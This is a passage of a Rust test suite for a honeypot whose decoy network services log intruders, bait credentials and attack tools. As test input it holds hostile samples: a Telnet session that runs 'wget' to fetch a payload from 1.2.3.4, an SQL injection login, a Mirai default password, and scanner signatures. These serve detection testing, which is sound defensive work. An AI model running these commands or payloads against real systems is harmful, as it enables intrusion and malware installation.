use super::*;
use crate::config::Options;
use std::pin::Pin;
use std::task::{Context, Poll};
use tokio::io::ReadBuf;
use tokio::net::TcpStream;

/// A connection that breaks after a number of writes.
struct Fragile {
    input: &'static [u8],
    writes: usize,
}

impl AsyncRead for Fragile {
    fn poll_read(
        mut self: Pin<&mut Self>,
        _: &mut Context<'_>,
        buffer: &mut ReadBuf<'_>,
    ) -> Poll<Result<()>> {
        if self.input.is_empty() {
            return Poll::Ready(Err(ErrorKind::ConnectionReset.into()));
        }
        let n = buffer.remaining().min(self.input.len());
        buffer.put_slice(&self.input[..n]);
        self.input = &self.input[n..];
        Poll::Ready(Ok(()))
    }
}

impl AsyncWrite for Fragile {
    fn poll_write(
        mut self: Pin<&mut Self>,
        _: &mut Context<'_>,
        data: &[u8],
    ) -> Poll<Result<usize>> {
        Poll::Ready(if self.writes == 0 {
            Err(ErrorKind::BrokenPipe.into())
        } else {
            self.writes -= 1;
            Ok(data.len())
        })
    }
    fn poll_flush(self: Pin<&mut Self>, _: &mut Context<'_>) -> Poll<Result<()>> {
        Poll::Ready(Ok(()))
    }
    fn poll_shutdown(self: Pin<&mut Self>, _: &mut Context<'_>) -> Poll<Result<()>> {
        Poll::Ready(Ok(()))
    }
}

#[tokio::test(start_paused = true)]
async fn broken_connections_end_the_visit() {
    let hub = Arc::new(Hub::new(&closed(), "/nonexistent/s.json".into()).unwrap());
    for (service, input, writes) in [
        (Service::Ssh, b"x".as_slice(), 2),
        (Service::Redis, b"x", 2),
        (Service::Http, b"GET / HTTP/1.1\r\n\r\n", 1),
        (Service::Telnet, b"a\nb\na\nb\na\nb\n", 9),
        (Service::Ftp, b"SYST\nLIST\nUSER a\nPASS b\nQUIT\n", 6),
        (Service::Mysql, b"x", 2),
        (
            Service::Smtp,
            b"EHLO a\nAUTH LOGIN\neA==\neA==\nNOOP\nQUIT\n",
            7,
        ),
    ] {
        for allowed in 0..=writes {
            let visit = Visit {
                stream: BufReader::new(Box::new(Fragile {
                    input,
                    writes: allowed,
                })),
                ip: Ipv4Addr::LOCALHOST.into(),
                service,
                hub: hub.clone(),
                decoy: Arc::new(Decoy::new(&Options::default(), None)),
                typed: Vec::new(),
            };
            let result = visit.run().await;
            // An empty write needs no connection: only the banner or answer counts.
            let needed = if matches!(service, Service::Ssh | Service::Redis) {
                1
            } else {
                writes
            };
            assert_eq!(result.is_ok(), allowed >= needed, "{service:?} {allowed}");
        }
    }
}

#[test]
fn parsing() {
    let r = parse_head("POST /login HTTP/1.1\r\nContent-Length: 12\r\nauthorization: x\r\n\r\n");
    assert_eq!((r.method, r.path, r.length), ("POST", "/login", 12));
    assert_eq!(r.authorization, Some("x"));
    assert_eq!(trap_path("/ADMIN/index.php"), Some("/admin"));
    assert_eq!(trap_path("/"), None);
    assert_eq!(
        form_field("password=x&username=a%40b.c+d%", &["username"]).as_deref(),
        Some("a@b.c d%")
    );
    assert_eq!(url_decode("%é%zz"), "%é%zz");
}

/// Throws pseudo-random bytes at every decoy: none may panic or stop answering.
#[tokio::test(start_paused = true)]
async fn survives_garbage() {
    let path = std::env::temp_dir().join("miellat-traps-test/none.json");
    let hub = Arc::new(Hub::new(&Options::default(), path).unwrap());
    let decoy = Arc::new(Decoy::new(&Options::default(), None));
    let mut seed: u64 = 0x9E37_79B9_7F4A_7C15;
    for service in Service::ALL {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let address = listener.local_addr().unwrap();
        for round in 0..200 {
            let mut data = match round % 4 {
                0 => b"GET / HTTP/1.1\r\nContent-Length: ".to_vec(),
                1 => b"POST /%".to_vec(),
                2 => b"USER ".to_vec(),
                _ => vec![],
            };
            for _ in 0..round * 3 {
                seed ^= seed << 13;
                seed ^= seed >> 7;
                seed ^= seed << 17;
                data.push(seed as u8);
            }
            let mut client = TcpStream::connect(address).await.unwrap();
            let (stream, peer) = listener.accept().await.unwrap();
            let visit = Visit {
                stream: BufReader::new(Box::new(stream)),
                ip: peer.ip(),
                service,
                hub: hub.clone(),
                decoy: decoy.clone(),
                typed: Vec::new(),
            };
            let task = tokio::spawn(visit.run());
            let _ = client.write_all(&data).await;
            drop(client);
            if let Err(e) = task.await {
                panic!("{service:?} round {round}: {e}");
            }
        }
    }
}

fn profile(profile: Profile) -> Options {
    Options {
        profile,
        ..Options::default()
    }
}

/// Decoys that never let anyone in.
fn closed() -> Options {
    Options {
        webhook_id: Some("x".into()),
        open_decoys: false,
        ..Options::default()
    }
}

struct Lab {
    hub: Arc<Hub>,
    address: SocketAddr,
}

async fn lab(service: Service, profile: Profile) -> Lab {
    lab_with(service, profile, closed()).await
}

async fn open_lab(service: Service) -> Lab {
    let options = Options {
        open_decoys: true,
        ..closed()
    };
    lab_with(service, Profile::Nas, options).await
}

async fn lab_with(service: Service, profile: Profile, options: Options) -> Lab {
    let hub = Arc::new(Hub::new(&options, "/nonexistent/s.json".into()).unwrap());
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let address = listener.local_addr().unwrap();
    let options = Options {
        profile,
        ..Options::default()
    };
    let decoy = Arc::new(Decoy::new(&options, None));
    tokio::spawn(serve(listener, service, hub.clone(), decoy));
    Lab { hub, address }
}

impl Lab {
    /// Sends everything at once and returns the whole answer.
    async fn talk(&self, data: &[u8]) -> String {
        let mut client = TcpStream::connect(self.address).await.unwrap();
        client.write_all(data).await.unwrap();
        let mut answer = Vec::new();
        let _ = client.read_to_end(&mut answer).await;
        String::from_utf8_lossy(&answer).into_owned()
    }

    fn events(&self) -> Vec<(Kind, Option<String>, Option<String>)> {
        std::iter::from_fn(|| self.hub.next_queued())
            .map(|e| (e.kind, e.username, e.detail))
            .collect()
    }
}

#[tokio::test]
async fn http_pages() {
    let lab = lab(Service::Http, Profile::Nas).await;
    let home = lab.talk(b"GET /?x HTTP/1.1\r\nHost: a\r\n\r\n").await;
    assert!(home.starts_with("HTTP/1.1 200 OK\r\nServer: nginx\r\n"));
    assert!(home.contains("<h1>NAS-Backup</h1>"));
    assert!(
        lab.talk(b"GET /favicon.ico\n\n")
            .await
            .starts_with("HTTP/1.1 404")
    );
    let head = lab.talk(b"HEAD / HTTP/1.1\r\n\r\n").await;
    assert!(head.starts_with("HTTP/1.1 200") && head.ends_with("\r\n\r\n"));
    assert_eq!(lab.events(), vec![(Kind::Connection, None, None)]);
    let trap = lab.talk(b"GET /.git HTTP/1.1\r\n\r\n").await;
    assert!(trap.starts_with("HTTP/1.1 403"));
    assert_eq!(
        lab.events(),
        vec![(Kind::TrapPath, None, Some("/.git".into()))]
    );
    let too_long = [b"GET /".as_slice(), &[b'a'; MAX_HEAD - 5]].concat();
    assert_eq!(lab.talk(&too_long).await, "");
}

#[tokio::test]
async fn http_login_never_leaks_the_password() {
    let lab = lab(Service::Http, Profile::Camera).await;
    let body = "username=bob%3Cb%3E&password=hunter2";
    let post = format!(
        "POST /login HTTP/1.1\r\nContent-Length: {}\r\n\r\n{body}",
        body.len()
    );
    let answer = lab.talk(post.as_bytes()).await;
    assert!(answer.starts_with("HTTP/1.1 401") && answer.contains("IP Camera"));
    let json: Vec<_> = std::iter::from_fn(|| lab.hub.next_queued())
        .map(|e| serde_json::to_string(&e).unwrap())
        .collect();
    assert_eq!(json.len(), 2);
    assert!(json[1].contains("bob?b?"));
    assert!(!json.concat().contains("hunter2"));
    let basic = lab
        .talk(b"GET / HTTP/1.1\r\nAuthorization: Basic eDp5\r\n\r\n")
        .await;
    assert!(basic.starts_with("HTTP/1.1 401"));
}

#[tokio::test]
async fn ftp_dialogue() {
    let lab = lab(Service::Ftp, Profile::Printer).await;
    let answer = lab
        .talk(b"SYST\r\nLIST\r\nuser bob\r\nPASS hunter2\r\nQUIT\r\n")
        .await;
    let codes: Vec<_> = answer.lines().map(|l| &l[..3]).collect();
    assert_eq!(codes, ["220", "215", "530", "331", "530", "221"]);
    assert!(answer.contains("printer"));
    assert_eq!(
        lab.events(),
        vec![
            (Kind::Connection, None, None),
            (Kind::LoginAttempt, Some("bob".into()), None)
        ]
    );
    let answer = lab.talk(&b"PASS x\r\n".repeat(LOGIN_TRIES)).await;
    assert_eq!(answer.matches("530").count(), LOGIN_TRIES);
    // Not slowed down during a pause.
    lab.hub.command(br#"{"action":"pause","minutes":5}"#, false);
    let answer = lab.talk(&b"NOOP\r\n".repeat(50)).await;
    assert_eq!(answer.matches("530").count(), 50);
    assert_eq!(lab.talk(&[b'a'; MAX_LINE + 1]).await.lines().count(), 1);
}

#[tokio::test]
async fn telnet_dialogue() {
    let lab = lab(Service::Telnet, Profile::Nas).await;
    // Negotiation (DO, sub-negotiation, NOP), a corrected typo, then three logins.
    let answer = lab
        .talk(b"\xff\xfd\x01\xff\xfa\x18\x00x\xff\xf0\xff\xf1rootx\x7f\r\nhunter2\r\nb\r\0c\r\0d\ne\n")
        .await;
    assert_eq!(answer.matches("nas-backup login: ").count(), 3);
    assert_eq!(answer.matches("Login incorrect").count(), 3);
    assert_eq!(
        lab.events()[1],
        (Kind::LoginAttempt, Some("root".into()), None)
    );
}

#[tokio::test]
async fn simple_decoys() {
    for (service, hello, expected) in [
        (Service::Ssh, "SSH-2.0-x\r\n", "SSH-2.0-OpenSSH"),
        (Service::Vnc, "RFB 003.008\n", "RFB 003.008\n"),
        (Service::Mysql, "x", "Access denied"),
        (Service::Redis, "INFO\r\n", "-NOAUTH"),
        (Service::Rtsp, "OPTIONS\r\n", "RTSP/1.0 401"),
        (Service::Smb, "x", ""),
        (Service::Rdp, "x", ""),
        (Service::Mqtt, "x", ""),
        (Service::Printer, "x", ""),
    ] {
        let lab = lab(service, Profile::Nas).await;
        let answer = lab.talk(hello.as_bytes()).await;
        assert!(answer.contains(expected), "{service:?}: {answer}");
        assert_eq!(lab.events(), vec![(Kind::Connection, None, None)]);
    }
}

#[tokio::test]
async fn idle_visitors_are_disconnected_and_limited() {
    let lab = lab(Service::Smb, Profile::Nas).await;
    let mut idle = Vec::new();
    for _ in 0..8 {
        idle.push(TcpStream::connect(lab.address).await.unwrap());
    }
    // The ninth is closed at once, the others when the session times out.
    let start = std::time::Instant::now();
    assert_eq!(lab.talk(b"").await, "");
    assert!(start.elapsed() < SESSION / 2);
    assert_eq!(idle[0].read(&mut [0; 8]).await.unwrap(), 0);
    assert!(start.elapsed() >= SESSION / 2);
}

#[tokio::test]
async fn busy_port_is_an_error() {
    let first = listen(Service::Rtsp).await.unwrap();
    assert_eq!(first.local_addr().unwrap().port(), 8554);
    assert!(listen(Service::Rtsp).await.is_err());
}

#[test]
fn custom_page_replaces_the_default() {
    let decoy = Decoy::new(&profile(Profile::Printer), Some("mine".into()));
    assert_eq!(decoy.page, "mine");
    assert_eq!(decoy.server(), "HTTP/1.1 Embedded");
    assert_eq!(Decoy::new(&profile(Profile::Camera), None).host(), "ipcam");
}

/// A visitor can leave after any byte: the visit ends, without a false login alert.
#[tokio::test(start_paused = true)]
async fn visitors_leaving_in_the_middle() {
    for (service, dialogue) in [
        (
            Service::Telnet,
            b"\xff\xfa\x18\xff\xf0\xff\xfd\x01bob\r\npw\r".as_slice(),
        ),
        (Service::Telnet, b"\rbob\r\rpw\r"),
        (Service::Ftp, b"USER bob\r\nPASS pw\n"),
        (Service::Smtp, b"AUTH LOGIN\r\neA==\r\neA==\n"),
        (
            Service::Http,
            b"POST / HTTP/1.1\r\nContent-Length: 9\r\n\r\nuser=bobx",
        ),
    ] {
        for cut in 0..=dialogue.len() {
            let options = Options {
                webhook_id: Some("x".into()),
                ..Options::default()
            };
            let hub = Arc::new(Hub::new(&options, "/nonexistent/s.json".into()).unwrap());
            let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
            let mut client = TcpStream::connect(listener.local_addr().unwrap())
                .await
                .unwrap();
            let (stream, peer) = listener.accept().await.unwrap();
            client.write_all(&dialogue[..cut]).await.unwrap();
            client.shutdown().await.unwrap();
            let visit = Visit {
                stream: BufReader::new(Box::new(stream)),
                ip: peer.ip(),
                service,
                hub: hub.clone(),
                decoy: Arc::new(Decoy::new(&Options::default(), None)),
                typed: Vec::new(),
            };
            let _ = visit.run().await;
            let complete = cut == dialogue.len();
            assert_eq!(hub.next_queued().is_some(), complete, "{service:?} {cut}");
        }
    }
}

#[tokio::test]
async fn reset_before_any_data() {
    let hub = Arc::new(Hub::new(&Options::default(), "/nonexistent/s.json".into()).unwrap());
    for service in Service::ALL {
        let visit = Visit {
            stream: BufReader::new(Box::new(Fragile {
                input: b"",
                writes: 9,
            })),
            ip: Ipv4Addr::LOCALHOST.into(),
            service,
            hub: hub.clone(),
            decoy: Arc::new(Decoy::new(&Options::default(), None)),
            typed: Vec::new(),
        };
        // Redis reads in a loop: leaving is its normal end.
        assert_eq!(visit.run().await.is_err(), service != Service::Redis);
    }
}

#[cfg(target_os = "linux")]
#[tokio::test]
async fn accept_errors_do_not_stop_the_decoy() {
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    listener.set_nonblocking(true).unwrap();
    // Shutting down a copy makes every accept() fail.
    let copy = listener.try_clone().unwrap();
    let listener = TcpListener::from_std(listener).unwrap();
    let hub = Arc::new(Hub::new(&Options::default(), "/nonexistent/s.json".into()).unwrap());
    let decoy = Arc::new(Decoy::new(&Options::default(), None));
    let task = tokio::spawn(serve(listener, Service::Smb, hub, decoy));
    socket2::SockRef::from(&copy)
        .shutdown(std::net::Shutdown::Both)
        .unwrap();
    assert!(timeout(SECOND * 2, task).await.is_err(), "still running");
}

async fn visit(service: Service, input: &'static [u8]) -> (Result<()>, Arc<Hub>) {
    let options = closed();
    let hub = Arc::new(Hub::new(&options, "/nonexistent/s.json".into()).unwrap());
    let visit = Visit {
        stream: BufReader::new(Box::new(Fragile { input, writes: 99 })),
        ip: Ipv4Addr::LOCALHOST.into(),
        service,
        hub: hub.clone(),
        decoy: Arc::new(Decoy::new(&Options::default(), None)),
        typed: Vec::new(),
    };
    (visit.run().await, hub)
}

#[tokio::test(start_paused = true)]
async fn ftp_stops_after_three_tries() {
    // A fourth read would hit the end of the input, which is an error here.
    let (result, _) = visit(Service::Ftp, b"PASS a\nPASS b\nPASS c\n").await;
    assert!(result.is_ok());
}

#[tokio::test(start_paused = true)]
async fn telnet_codes_are_only_skipped_for_telnet() {
    let (_, hub) = visit(Service::Ftp, b"USER a\xff\xfbbc\nPASS x\n").await;
    assert_eq!(
        hub.next_queued().unwrap().username.as_deref(),
        Some("a??bc")
    );
}

#[tokio::test(start_paused = true)]
async fn line_length_limit() {
    let line = |n: usize| -> &'static [u8] {
        Box::leak(
            format!("QUIT{}\n", " ".repeat(n - 4))
                .into_bytes()
                .into_boxed_slice(),
        )
    };
    assert!(visit(Service::Ftp, line(MAX_LINE)).await.0.is_ok());
    let error = visit(Service::Ftp, line(MAX_LINE + 1)).await.0.unwrap_err();
    assert_eq!(error.kind(), ErrorKind::InvalidData);
}

#[tokio::test]
async fn silent_visitors_get_no_answer() {
    let lab = lab(Service::Sip, Profile::Nas).await;
    let mut client = TcpStream::connect(lab.address).await.unwrap();
    client.shutdown().await.unwrap();
    let mut answer = Vec::new();
    client.read_to_end(&mut answer).await.unwrap();
    assert!(answer.is_empty());
}

#[tokio::test]
async fn a_decoy_turned_off_hangs_up_in_silence() {
    let lab = lab(Service::Ftp, Profile::Nas).await;
    let order = |on| format!(r#"{{"action":"decoy","service":"ftp","on":{on}}}"#);
    lab.hub.command(order(false).as_bytes(), false);
    assert_eq!(lab.talk(b"").await, "");
    assert_eq!(lab.hub.panel()["summary"]["total"], 0);
    lab.hub.command(order(true).as_bytes(), false);
    assert!(lab.talk(b"QUIT\r\n").await.starts_with("220"));
}

/// Only needed to play the visitor.
fn base64(text: &str) -> String {
    const DIGITS: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in text.as_bytes().chunks(3) {
        let byte = |i: usize| u32::from(chunk.get(i).copied().unwrap_or(0));
        let bits = byte(0) << 16 | byte(1) << 8 | byte(2);
        for i in 0..4 {
            let digit = DIGITS[(bits >> (18 - 6 * i) & 63) as usize];
            out.push(if i > chunk.len() {
                '='
            } else {
                char::from(digit)
            });
        }
    }
    out
}

/// The fake password is read in a trap page, then recognized wherever it is tried.
#[tokio::test]
async fn the_fake_password_is_recognized_everywhere() {
    for path in ["/passwords.txt", "/.env", "/config.json"] {
        let lab = lab(Service::Http, Profile::Nas).await;
        let page = lab
            .talk(format!("GET {path} HTTP/1.1\r\n\r\n").as_bytes())
            .await;
        assert!(page.starts_with("HTTP/1.1 200") && page.contains("text/plain"));
        let bait = lab.hub.bait(path).unwrap();
        assert!(page.contains(&bait) && page.contains(BAIT_USER), "{page}");
    }
    for (service, right) in [
        (Service::Ftp, "USER bob\r\nPASS {}\r\nQUIT\r\n"),
        (Service::Telnet, "bob\r\n{}\r\n"),
        (
            Service::Http,
            "POST / HTTP/1.1\r\nContent-Length: 28\r\n\r\nuser=bob&pass={}",
        ),
        (
            Service::Http,
            "GET /.env HTTP/1.1\r\nAuthorization: Basic {b}\r\n\r\n",
        ),
    ] {
        for stolen in [true, false] {
            let lab = lab(service, Profile::Nas).await;
            let bait = lab.hub.bait("/.env").unwrap();
            let password = if stolen {
                bait.clone()
            } else {
                "x".repeat(bait.len())
            };
            let basic = base64(&format!("{BAIT_USER}:{password}"));
            let text = right.replace("{}", &password).replace("{b}", &basic);
            let answer = lab.talk(text.as_bytes()).await;
            assert!(
                !answer.contains(&bait),
                "never given to someone who logs in"
            );
            let events: Vec<_> = std::iter::from_fn(|| lab.hub.next_queued()).collect();
            let kind = if stolen {
                Kind::BaitLogin
            } else {
                Kind::LoginAttempt
            };
            assert!(
                events.iter().any(|e| e.kind == kind),
                "{service:?} {stolen}"
            );
            assert!(
                events
                    .iter()
                    .all(|e| e.kind == kind
                        || !matches!(e.kind, Kind::BaitLogin | Kind::LoginAttempt))
            );
            assert!(!serde_json::to_string(&events).unwrap().contains(&password));
        }
    }
}

#[tokio::test]
async fn answers_get_slower() {
    let lab = lab(Service::Http, Profile::Nas).await;
    let time = async || {
        let start = std::time::Instant::now();
        lab.talk(b"GET / HTTP/1.1\r\n\r\n").await;
        start.elapsed()
    };
    time().await;
    for _ in 0..12 {
        lab.talk(b"GET /a HTTP/1.1\r\n\r\n").await;
    }
    assert!(time().await >= SECOND * 5);
}

#[tokio::test]
async fn usernames_on_every_decoy_that_shows_them() {
    let mysql = [&[1; 36][..], b"root\0"].concat();
    for (service, data, user, answer) in [
        (
            Service::Rdp,
            b"\x03\0\0\x20\x1b\xe0\0\0\0\0\0Cookie: mstshash=root\r\n".as_slice(),
            Some("root"),
            "",
        ),
        (Service::Mysql, &mysql, Some("root"), "Access denied"),
        (
            Service::Redis,
            b"INFO\r\nAUTH root pw\r\n",
            Some("root"),
            "-WRONGPASS",
        ),
        (Service::Redis, b"AUTH pw\r\n", None, "-WRONGPASS"),
        (
            Service::Mqtt,
            b"\x10\x15\0\x04MQTT\x04\xc2\0\x3c\0\x01c\0\x04root\0\x02pw",
            Some("root"),
            "\x20\x02",
        ),
    ] {
        let lab = lab(service, Profile::Nas).await;
        assert!(lab.talk(data).await.contains(answer), "{service:?}");
        let expected = (Kind::LoginAttempt, user.map(String::from), None);
        assert_eq!(lab.events().pop(), Some(expected), "{service:?}");
    }
}

#[tokio::test]
async fn tools_and_web_attacks_are_reported() {
    let web = lab(Service::Http, Profile::Nas).await;
    web.talk(b"GET /admin HTTP/1.1\r\nUser-Agent: Nikto\r\n\r\n")
        .await;
    let events = web.events();
    assert_eq!(events[1], (Kind::Tool, None, Some("Nikto".into())));
    assert_eq!(events[2], (Kind::TrapPath, None, Some("/admin".into())));
    let body = "username=a%27+or+1%3D1&password=x";
    let head = format!(
        "POST /cgi-bin/luci HTTP/1.1\r\nContent-Length: {}\r\n\r\n",
        body.len()
    );
    web.talk((head + body).as_bytes()).await;
    let events = web.events();
    assert_eq!(
        events[0],
        (Kind::WebAttack, None, Some("SQL injection".into()))
    );
    assert_eq!(events[1].0, Kind::LoginAttempt);
    assert!(events.iter().all(|e| e.0 != Kind::TrapPath), "said once");
    let web = lab(Service::Http, Profile::Nas).await;
    web.talk(b"GET /nice%20ports%2C/Trinity.txt.bak HTTP/1.0\r\n\r\n")
        .await;
    assert_eq!(web.events()[1], (Kind::Tool, None, Some("Nmap".into())));

    // A camera virus gives itself away by its passwords, which are never kept.
    let telnet = lab(Service::Telnet, Profile::Camera).await;
    telnet.talk(b"root\r\nxc3511\r\n").await;
    let events: Vec<_> = std::iter::from_fn(|| telnet.hub.next_queued()).collect();
    assert_eq!(events[1].detail.as_deref(), Some("Mirai"));
    assert_eq!(events[2].tool.as_deref(), Some("Mirai"));
    assert!(!serde_json::to_string(&events).unwrap().contains("xc3511"));

    // An honest program is only named in the alerts it raises anyway.
    let ssh = lab(Service::Ssh, Profile::Nas).await;
    ssh.talk(b"SSH-2.0-libssh_0.10\r\n").await;
    assert_eq!(ssh.events().len(), 1);
    ssh.hub.observe(
        "127.0.0.1".parse().unwrap(),
        Service::Ftp,
        Kind::TrapPath,
        None,
        None,
    );
    assert_eq!(
        ssh.hub.next_queued().unwrap().tool.as_deref(),
        Some("libssh")
    );
}

#[tokio::test]
async fn traps_of_the_user() {
    for (service, order) in [
        (Service::Http, ""),
        (Service::Ftp, "USER x\r\nPASS {}\r\n"),
        (Service::Smtp, "AUTH LOGIN\r\neA==\r\n{64}\r\n"),
        (Service::Smtp, "AUTH PLAIN {plain}\r\n"),
        (Service::Smtp, "AUTH PLAIN\r\n{plain}\r\n"),
        (Service::Redis, "AUTH {}\r\n"),
    ] {
        let lab = lab(service, Profile::Nas).await;
        lab.hub.command(
            r#"{"action":"trap","name":"Cloud privé"}"#.as_bytes(),
            false,
        );
        let trap = lab.hub.panel()["traps"]["Cloud privé"].clone();
        let text = |name: &str| trap[name].as_str().unwrap().to_string();
        let (link, password) = (
            format!("GET /s/{} HTTP/1.1\r\n\r\n", text("token")),
            text("password"),
        );
        let order = if order.is_empty() { &link } else { order };
        let order = order
            .replace("{}", &password)
            .replace("{64}", &base64(&password))
            .replace("{plain}", &base64(&format!("\0x\0{password}")));
        lab.talk(order.as_bytes()).await;
        let (kind, _, detail) = lab.events().pop().unwrap();
        let expected = if service == Service::Http {
            Kind::TrapLink
        } else {
            Kind::BaitLogin
        };
        assert_eq!(
            (kind, detail.as_deref()),
            (expected, Some("Cloud privé")),
            "{order}"
        );
        let trap = lab.hub.panel()["traps"]["Cloud privé"].clone();
        assert!(trap["used"].as_u64() >= trap["created"].as_u64(), "{trap}");
    }
    let lab = lab(Service::Http, Profile::Nas).await;
    assert!(
        lab.talk(b"GET /s/unknown HTTP/1.1\r\n\r\n")
            .await
            .contains("404")
    );
}

#[tokio::test]
async fn postgres_and_smtp_dialogues() {
    let start = b"\0\0\0\x20\0\x03\0\0application_name\0x\0user\0bob\0\0";
    for encrypted in [false, true] {
        let lab = lab(Service::Postgres, Profile::Nas).await;
        let mut client = TcpStream::connect(lab.address).await.unwrap();
        let mut answer = [0; 9];
        if encrypted {
            client
                .write_all(b"\0\0\0\x08\x04\xd2\x16\x2f")
                .await
                .unwrap();
            client.read_exact(&mut answer[..1]).await.unwrap();
            assert_eq!(answer[0], b'N');
        }
        client.write_all(start).await.unwrap();
        client.read_exact(&mut answer).await.unwrap();
        client.write_all(b"p\0\0\0\x07pw\0").await.unwrap();
        let mut end = Vec::new();
        client.read_to_end(&mut end).await.unwrap();
        assert!(String::from_utf8_lossy(&end).contains("authentication failed"));
        assert_eq!(
            lab.events().pop(),
            Some((Kind::LoginAttempt, Some("bob".into()), None))
        );
    }
    let lab = lab(Service::Smtp, Profile::Nas).await;
    let answer = lab.talk(b"EHLO a\r\nMAIL FROM:<a>\r\nQUIT\r\n").await;
    let codes: Vec<_> = answer.lines().map(|l| &l[..3]).collect();
    assert_eq!(codes, ["220", "250", "250", "530", "221"]);
    assert_eq!(
        lab.talk(&b"NOOP\r\n".repeat(20))
            .await
            .matches("530")
            .count(),
        20
    );
}

#[tokio::test]
async fn decoys_for_programs() {
    for (service, order, answer, kind) in [
        (
            Service::Elastic,
            "GET / HTTP/1.1",
            "for Search",
            Kind::Connection,
        ),
        (Service::Elastic, "POST /a HTTP/1.1", "[]", Kind::Connection),
        (
            Service::Docker,
            "GET /v1.43/version HTTP/1.1",
            "24.0.7",
            Kind::Connection,
        ),
        (
            Service::Docker,
            "POST /containers/create HTTP/1.1",
            "[]",
            Kind::WebAttack,
        ),
        (
            Service::Sip,
            "OPTIONS sip:a SIP/2.0",
            "401 Unauthorized",
            Kind::Connection,
        ),
    ] {
        let lab = lab(service, Profile::Nas).await;
        let text = lab.talk(format!("{order}\r\n\r\n").as_bytes()).await;
        assert!(text.contains(answer), "{order}: {text}");
        assert_eq!(lab.events().pop().unwrap().0, kind, "{order}");
    }
}

#[tokio::test]
async fn robots_get_lost() {
    let lab = lab(Service::Http, Profile::Nas).await;
    let robots = lab.talk(b"GET /robots.txt HTTP/1.1\r\n\r\n").await;
    assert!(robots.contains("Disallow: /archive/"));
    let mut path = "/archive/".to_string();
    let mut seen = std::collections::HashSet::new();
    for _ in 0..5 {
        let page = lab
            .talk(format!("GET {path} HTTP/1.1\r\n\r\n").as_bytes())
            .await;
        assert_eq!(page.matches("<li>").count(), 7);
        path = page.split('"').nth(1).unwrap().to_string();
        assert!(seen.insert(path.clone()), "always further");
    }
    assert_eq!(maze("/archive/a"), maze("/archive/a"));
    assert_eq!(lab.events().last().unwrap().2.as_deref(), Some("/archive"));
}

#[tokio::test]
async fn decoys_written_by_the_user() {
    let json =
        r#"{"custom_decoys":[{"name":"Alarme <b>","banner":"Hi\\r\\n","answer":"No\\\\n"}]}"#;
    let decoy = Arc::new(Decoy::new(&Options::parse(json).unwrap(), None));
    for (service, name, expected) in [
        (Service::Custom1, Some("Alarme ?b?"), "Hi\r\nNo\\n"),
        (Service::Custom2, None, ""),
    ] {
        let options = Options {
            webhook_id: Some("x".into()),
            ..Options::default()
        };
        let hub = Arc::new(Hub::new(&options, "/nonexistent/s.json".into()).unwrap());
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let address = listener.local_addr().unwrap();
        tokio::spawn(serve(listener, service, hub.clone(), decoy.clone()));
        let lab = Lab { hub, address };
        assert_eq!(lab.talk(b"x").await, expected);
        assert_eq!(
            lab.events(),
            [(Kind::Connection, None, name.map(String::from))]
        );
    }
}

#[tokio::test]
async fn strangers_on_the_database_port() {
    let lab = lab(Service::Postgres, Profile::Nas).await;
    lab.talk(b"GET / HTTP/1.0\r\n\r\n").await;
    assert_eq!(lab.events(), vec![(Kind::Connection, None, None)]);
}

/// The visitor hangs up while the decoy answers.
#[tokio::test(start_paused = true)]
async fn answers_nobody_reads() {
    for (service, input) in [
        (Service::Postgres, b"\0\0\0\x08\x04\xd2\x16\x2f".as_slice()),
        (Service::Postgres, b"\0\0\0\x20\0\x03\0\0user\0bob\0\0"),
        (Service::Redis, b"INFO\r\n"),
        (Service::Sip, b"x"),
    ] {
        let visit = Visit {
            stream: BufReader::new(Box::new(Fragile { input, writes: 0 })),
            ip: Ipv4Addr::LOCALHOST.into(),
            service,
            hub: Arc::new(Hub::new(&Options::default(), "/nonexistent/s.json".into()).unwrap()),
            decoy: Arc::new(Decoy::new(&Options::default(), None)),
            typed: Vec::new(),
        };
        assert!(visit.run().await.is_err(), "{service:?}");
    }
}

impl Lab {
    fn sessions(&self) -> Vec<String> {
        let list = self.hub.devices();
        let device = &list[0];
        let lines = device["sessions"][0]["lines"].as_array().unwrap();
        lines.iter().map(|l| l.as_str().unwrap().into()).collect()
    }
}

#[tokio::test]
async fn an_intruder_in_the_terminal() {
    let lab = open_lab(Service::Telnet).await;
    let answer = lab
        .talk(b"root\r\na1\r\nroot\r\na2\r\nroot\r\na3\r\nls\r\n\r\ncd /tmp; wget http://1.2.3.4/x\r\nexit\r\n")
        .await;
    assert_eq!(answer.matches("Login incorrect").count(), 2);
    assert!(answer.contains("passwords.txt") && answer.contains("unreachable"));
    let events = lab.events();
    let has = |kind| events.iter().find(|e| e.0 == kind).cloned();
    assert_eq!(has(Kind::Intrusion).unwrap().1.as_deref(), Some("root"));
    assert_eq!(has(Kind::Malware).unwrap().2.as_deref(), Some("wget"));
    let typed = ["[root]", "ls", "cd /tmp; wget http://1.2.3.4/x", "exit"];
    assert_eq!(lab.sessions(), typed, "without the passwords");
    // Someone who keeps typing is shown out in the end. A pause, not to be slowed down.
    lab.hub.command(br#"{"action":"pause","minutes":5}"#, false);
    let long = [b"a\r\nb\r\n".repeat(3), b"id\r\n".repeat(MAX_COMMANDS)].concat();
    assert_eq!(lab.talk(&long).await.matches("uid=").count(), MAX_COMMANDS);
}

#[tokio::test]
async fn an_intruder_in_the_files() {
    let lab = open_lab(Service::Ftp).await;
    let bait = lab.hub.bait("/.env").unwrap();
    let receiver = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = receiver.local_addr().unwrap().port();
    let files = tokio::spawn(async move {
        let mut files = Vec::new();
        for _ in 0..2 {
            let mut text = String::new();
            let (mut data, _) = receiver.accept().await.unwrap();
            data.read_to_string(&mut text).await.unwrap();
            files.push(text);
        }
        files
    });
    let order = format!(
        "USER backup\r\nPASS {bait}\r\nPWD\r\nCWD photos\r\nPASV\r\nLIST\r\n\
         PORT 127,0,0,1,{},{}\r\nLIST\r\nEPRT |1|127.0.0.1|{port}|\r\nRETR passwords.txt\r\n\
         RETR backup.sql\r\nDELE a\r\nPASS secret-word\r\nQUIT\r\n",
        port / 256,
        port % 256
    );
    let answer = lab.talk(order.as_bytes()).await;
    let codes: Vec<_> = answer.lines().map(|l| &l[..3]).collect();
    let expected = [
